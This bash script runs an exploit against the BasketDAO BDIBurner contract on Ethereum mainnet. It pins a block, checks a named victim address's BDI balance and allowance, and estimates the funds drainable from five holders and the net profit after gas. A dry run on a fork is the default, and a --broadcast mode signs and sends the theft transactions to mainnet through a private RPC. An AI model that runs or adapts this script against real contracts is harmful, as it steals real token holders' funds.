#!/usr/bin/env bash
# Guarded runner for EX-38 BasketDAO BDIBurner arbitrary-call exploit. DEFAULTS TO DRY-RUN.
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL="${RPC_URL:?export RPC_URL (Ethereum mainnet JSON-RPC)}"
PIN_BLOCK="${PIN_BLOCK:-26682336}"
SENDER_ADDRESS="${SENDER_ADDRESS:-0x000000000000000000000000000000000000BEEF}"
BDI="0x0309c98B1bffA350bcb3F9fB9780970CA32a5060"
BURN="0xae0D0fd7aBba7001A89ce5aa99C2514Da71bD89f"
VICTIM="0x1ECe8DD7CC65c7999B7890FB2719249609E94C56"
EXPECTED_BURNER_CODEHASH="0xaf69003e69f2b331e46d6fc919ac25d11a8532a15a1dcc57e223c9e35f08c808"
MODE="${1:---dry-run}"

echo "== EX-38 preflight =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "1" ]; then echo "ABORT: chain-id=$CHAIN_ID expected 1"; exit 1; fi
CODEHASH="$(cast keccak "$(cast code "$BURN" --block "$PIN_BLOCK" --rpc-url "$RPC_URL")")"
if [ "${CODEHASH,,}" != "${EXPECTED_BURNER_CODEHASH,,}" ]; then echo "ABORT: burner code hash mismatch: $CODEHASH"; exit 1; fi
VBAL="$(cast call "$BDI" "balanceOf(address)(uint256)" "$VICTIM" --block "$PIN_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')"
VALLOW="$(cast call "$BDI" "allowance(address,address)(uint256)" "$VICTIM" "$BURN" --block "$PIN_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "chain_id=1 pin_block=$PIN_BLOCK burner=$BURN code_hash=$CODEHASH"
echo "victim_bdi_wei=$VBAL victim_allowance_wei=$VALLOW"
if [ "$VBAL" -le 0 ] || [ "$VALLOW" -le 0 ]; then echo "ABORT: victim has no BDI balance/allowance"; exit 1; fi
echo "expected drainable (5 holders) ~1.081774515067996 BDI; expected net now ~\$59.85 after gas at recheck base fee; see REPORT.md"

case "$MODE" in
  --dry-run)
    echo "== DRY-RUN (no signing, no broadcast) =="
    SENDER_ADDRESS="$SENDER_ADDRESS" forge script script/Exploit.s.sol:ExploitScript \
      --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" --sender "$SENDER_ADDRESS" -vv
    ;;
  --broadcast)
    if [ "${CONFIRM_BROADCAST:-}" != "YES" ]; then echo "ABORT: set CONFIRM_BROADCAST=YES for broadcast"; exit 1; fi
    : "${PRIVATE_KEY:?export PRIVATE_KEY to broadcast}"
    BCAST_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"
    BCAST_CHAIN="$(cast chain-id --rpc-url "$BCAST_RPC")"
    if [ "$BCAST_CHAIN" != "1" ]; then echo "ABORT: broadcast chain-id=$BCAST_CHAIN expected 1"; exit 1; fi
    echo "== BROADCAST via configured private RPC endpoint (env) =="
    forge script script/Exploit.s.sol:ExploitScript \
      --rpc-url "$BCAST_RPC" --broadcast --private-key "$PRIVATE_KEY" -vv
    ;;
  *) echo "usage: ./run.sh [--dry-run|--broadcast]"; exit 1;;
esac
